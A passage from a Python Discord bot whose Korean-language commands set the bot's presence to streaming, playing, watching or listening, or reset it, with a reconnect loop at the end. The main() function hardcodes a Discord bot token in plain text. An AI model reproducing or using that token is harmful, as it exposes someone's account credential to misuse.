        "``` ♱ 먼저 상태 명령어(!활동, !방송 등)를 사용해 주세요. ♱ ```"
    )
    return

  try:
    current_time_ms = int(time.time() * 1000)
    start_time = current_time_ms - (seconds * 1000) if seconds > 0 else None

    if current_status["type"] == "streaming":
      activity = discord.Streaming(
          name=current_status["name"],
          url=current_status["url"],
          timestamps={"start": start_time},
      )
    else:
      activity = discord.Activity(
          type=current_status["type"],
          name=current_status["name"],
          timestamps={"start": start_time},
      )

    await bot.change_presence(activity=activity)
    await ctx.send(f"``` ♱ 경과 시간이 {seconds}초 전으로 설정되었습니다. ♱ ```")
  except Exception as e:
    await ctx.send(f"``` ♱ 변경 실패: {e} ♱ ```")

@bot.command(name="방송")
async def 방송(ctx, *, name: str = None):
  global current_status
  if not name:
    await ctx.send("``` ♱ 상태창에 표시할 내용을 입력해주세요. ♱ ```")
    return
  try:
    current_status["type"] = "streaming"
    current_status["name"] = name
    current_status["url"] = "https://www.twitch.tv/twitch"

    activity = discord.Streaming(name=name, url=current_status["url"])
    await bot.change_presence(activity=activity)
    await ctx.send(f"``` ♱ 방송 중 상태로 변경되었습니다: {name} ♱ ```")
  except Exception as e:
    await ctx.send(f"``` ♱ 변경 실패: {e} ♱ ```")

@bot.command(name="활동")
async def 활동(ctx, *, name: str = None):
  global current_status
  if not name:
    await ctx.send("``` ♱ 상태창에 표시할 내용을 입력해주세요. ♱ ```")
    return
  try:
    current_status["type"] = discord.ActivityType.playing
    current_status["name"] = name
    current_status["url"] = None

    activity = discord.Activity(type=current_status["type"], name=name)
    await bot.change_presence(activity=activity)
    await ctx.send(f"``` ♱ 하는 중 상태로 변경되었습니다: {name} ♱ ```")
  except Exception as e:
    await ctx.send(f"``` ♱ 변경 실패: {e} ♱ ```")

@bot.command(name="시청")
async def 시청(ctx, *, name: str = None):
  global current_status
  if not name:
    await ctx.send("``` ♱ 상태창에 표시할 내용을 입력해주세요. ♱ ```")
    return
  try:
    current_status["type"] = discord.ActivityType.watching
    current_status["name"] = name
    current_status["url"] = None

    activity = discord.Activity(type=current_status["type"], name=name)
    await bot.change_presence(activity=activity)
    await ctx.send(f"``` ♱ 시청 중 상태로 변경되었습니다: {name} ♱ ```")
  except Exception as e:
    await ctx.send(f"``` ♱ 변경 실패: {e} ♱ ```")

@bot.command(name="듣기")
async def 듣기(ctx, *, name: str = None):
  global current_status
  if not name:
    await ctx.send("``` ♱ 상태창에 표시할 내용을 입력해주세요. ♱ ```")
    return
  try:
    current_status["type"] = discord.ActivityType.listening
    current_status["name"] = name
    current_status["url"] = None

    activity = discord.Activity(type=current_status["type"], name=name)
    await bot.change_presence(activity=activity)
    await ctx.send(f"``` ♱ 듣는 중 상태로 변경되었습니다: {name} ♱ ```")
  except Exception as e:
    await ctx.send(f"``` ♱ 변경 실패: {e} ♱ ```")

@bot.command(name="상태초기화")
async def 상태초기화(ctx):
  global current_status
  try:
    current_status = {"type": None, "name": None, "url": None}
    await bot.change_presence(activity=None)
    await ctx.send("``` ♱ 상태가 초기화되었습니다. ♱ ```")
  except Exception as e:
    await ctx.send(f"``` ♱ 상태 초기화 실패: {e} ♱ ```")

async def main():
  token = "MTUyNTEyNzE5NjE0NDgyODUyNg.GH3S36.0OgDm25Jjq1jhLAbg3DaSV33O8HeMFk5Oe7WNg"

  while True:
    try:
      print("디스코드 봇 연결 시도 중...")
      async with bot:
        await bot.start(token)
    except Exception as e:
      print(f"오류 발생: {e}")
      print("5초 후 봇을 다시 연결합니다...")
      await asyncio.sleep(5)

if __name__ == "__main__":
    asyncio.run(main())